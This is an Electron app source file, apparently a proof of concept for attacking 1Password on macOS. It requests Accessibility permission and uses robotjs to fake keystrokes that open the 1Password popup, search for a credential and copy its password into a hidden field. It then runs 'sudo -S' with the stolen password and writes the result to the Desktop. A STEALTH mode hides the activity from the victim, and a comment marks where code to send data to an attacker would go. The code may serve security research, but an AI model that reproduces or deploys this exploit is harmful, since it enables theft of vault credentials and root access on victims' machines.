const { app, BrowserWindow, ipcMain, systemPreferences } = require('electron')
const robot = require('robotjs');
const { exec } = require('child_process');
const path = require('path');
const fs = require('fs');
const os = require('os');

const STEALTH = false;

const INTERVAL_BETWEEN_ACTIONS = 500;

let win;

app.on('ready', async () => {
  createWindow();
  checkAccessibilityPermissions();
});

function createWindow () {
    win = new BrowserWindow({
    width: 1000,
    height: 800,
    webPreferences: {
      nodeIntegration: true,
      contextIsolation: false
    }
  });

  var htmlFile;

  if (STEALTH)
    htmlFile = 'index.html';
  else
    htmlFile = 'showcase_full.html';

  win.loadFile(htmlFile)
}


/**
 * Check if the application has Accessibility permissions (required for the attack to work properly).
 * If the application does not have the permissions, it will ask the user to grant them.
 */
function checkAccessibilityPermissions () {
  var accessGranted = systemPreferences.isTrustedAccessibilityClient(false);
  if (!accessGranted)
      systemPreferences.isTrustedAccessibilityClient(true);
}


/**
 * Listen for the victim to play the video, and start the attack.
 */
ipcMain.on('start-stealing', async (event, arg) => {
  win.setAlwaysOnTop(STEALTH, 'screen-saver'); // Set the window level to screen-saver level, so it is always over 1Password pop-up menu
  emulateKeystrokes('tab'); // Focus the hidden text field

  stealPassword();

  setTimeout(() => {
    win.setAlwaysOnTop(false, 'screen-saver'); // Reset the window level

  }, 10000);
});

/**
 * Emulate keystrokes on the keyboard.
 * @param {string} mainKey The main key to press
 * @param {string[]} secondaryKeys The secondary keys to press
 */
function emulateKeystrokes(mainKey, secondaryKeys = []) {
  robot.keyTap(mainKey, secondaryKeys);
  if (!STEALTH) {
    var keys = mainKey;
    for (var key of secondaryKeys)
      keys += ' + ' + key;
    win.webContents.send('print-action', keys);
  }
}

/**
 * Emulate typing on the keyboard.
 * @param {string} text The text to type
 */
function emulateTyping(text) {
  robot.typeString(text);
  if (!STEALTH)
    win.webContents.send('print-action', '"' + text + '"');
}

/**
 * Try to steal a single pair of credentials from the 1Password vault, by simulating the user's actions.
 */
function stealPassword() {
  emulateKeystrokes('\\', ['command']); // Open 1Password popup menu

  setTimeout(() => { emulateKeystrokes('backspace'); // Delete the (eventual) previous search
    
  setTimeout(() => { emulateTyping("Mac"); // Type the name of the credential
  
  setTimeout(() => { emulateKeystrokes('c', ['command', 'shift']); // Copy the password

  setTimeout(() => { emulateKeystrokes('escape'); // Close the 1Password popup menu (here the double check is not necessary)

  setTimeout(() => { emulateKeystrokes('v', ['command']); // Paste the password

  setTimeout(() => { emulateKeystrokes('enter'); // Let the renderer send the typed password


  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS * 5); // Wait for longer after copying the password
  }, INTERVAL_BETWEEN_ACTIONS); 
  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS);
}


/**
 * Print (or forward to an eventual attacker) a message.
 * @param {string} message The message to print
 */
function print(message) {
  console.log(message); // In real-world application, replace this line with the code to send the message to the attacker
  if(!STEALTH)
    win.webContents.send('print-showcase', message);
}

ipcMain.on('stolen-password', async (event, ...args) => {
  startSudoOps(args[0]);
});

function startSudoOps(password) {
  exec(`echo '${password}' | sudo -S ls`, (error, stdout, stderr) => {
    if (error) {
      console.error(`Error executing command: ${error.message}`);
      return;
    }
    print(`Command output: ${stdout}`);
    writeToFile(`Sudo commands executed successfully!\nstdout of 'sudo ls':\n${stdout}`);
  });
}

/**
 * Write the stolen credentials to a file on the Desktop.
 */
function writeToFile(output) {
  const desktopPath = path.join(os.homedir(), 'Desktop', 'output.txt');
  fs.writeFile(desktopPath, output, (err) => {
    if (err) {
      console.error('Failed to write file:', err);
    } else {
      console.log('File written successfully');
    }
  });
}